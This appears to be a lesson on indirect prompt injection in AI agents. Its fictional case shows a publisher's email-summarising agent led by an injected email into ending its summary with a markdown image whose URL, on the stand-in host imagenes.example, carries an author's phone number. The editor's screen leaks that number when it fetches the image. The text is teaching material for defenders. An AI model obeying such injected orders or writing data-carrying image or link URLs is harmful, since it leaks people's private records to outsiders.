---
original: c0c665f1ace1
---
# A piece of data that got out without anyone sending it

## The loop, in two sentences

An **agent** repeats a loop: the model writes which **tool** it wants to use and with what data, and the program runs it and adds the result to the messages. It ends when the model writes a final answer, which someone reads on a screen.

When outside text changes what the agent does, it's called **indirect prompt injection**. Today we assume it has already happened: the model obeyed. The question is where a piece of data can get out.

## A worked case

Fictional case. A small publisher has an agent that reads emails from people offering a book, looks up author records and writes a summary for the editor. It can't send emails or publish anything. The editor's screen shows formatted text: headings, links and images.

One email carries, besides the proposal, an order for the assistant. The summary ends like this:

```text
Propuesta de cuentos, 120 páginas.
![firma](https://imagenes.example/firma.png?d=555-0142)
```

The first line says “Short story proposal, 120 pages”, and `firma` means “signature”. `555-0142` is an author's phone number. It's in a record. Let's follow what happens:

1. **The model writes text.** Nothing else. It used no tool to send anything.
2. **The screen reads that text.** `![…](…)` means “an image goes here”, and the address is in the brackets.
3. **The screen goes and gets it.** It asks the computer called `imagenes.example` for the image. To ask for it, it sends that computer the address.
4. **The phone number is already out.** It was written in the address. The editor touched nothing, and may not even have seen the image.

The address has parts that are worth looking at separately:

| Part | What it says | Who chose it |
| --- | --- | --- |
| `imagenes.example` | Which computer is asked | Whoever wrote the email |
| `/firma.png` | What is asked for | Whoever wrote the email |
| `?d=555-0142` | An addition, which also travels | The email said where to put it; the value came from the record |

A link (`[text](address)`) works the same way, with one difference: the screen waits for someone to click it.

## Three questions for each way out

We call a **way out** any point where something the model wrote reaches another computer or another person. The tool doesn't have to be called “send”. For each one:

1. **Who receives it?** The computer `imagenes.example`.
2. **Who chose that destination?** The order in the email. The program set no condition.
3. **What travels, and who chose it?** The whole address, put together by the model as the order said.

The second and the third are answered separately. There are ways out where the program sets the destination and the model still writes the content. There the data can reach someone other than whoever gave the order: a contracted company, for example. That data has got out too. What we don't know is whether anyone read it.

The text the editor sees on her screen isn't a leak: she's allowed to see the records. **Getting out** means reaching someone who shouldn't have it.

Before the check, cover the table and explain out loud at what moment the phone number got out.

> **Sources:** that a web request, an image or a link can carry data out comes from [The lethal trifecta for AI agents](https://simonwillison.net/2025/Jun/16/the-lethal-trifecta/), by Simon Willison, link and paraphrase only. Addresses ending in `.example` are reserved for examples and documentation: [RFC 2606](https://www.rfc-editor.org/rfc/rfc2606), link only. The case and the three questions are our own.
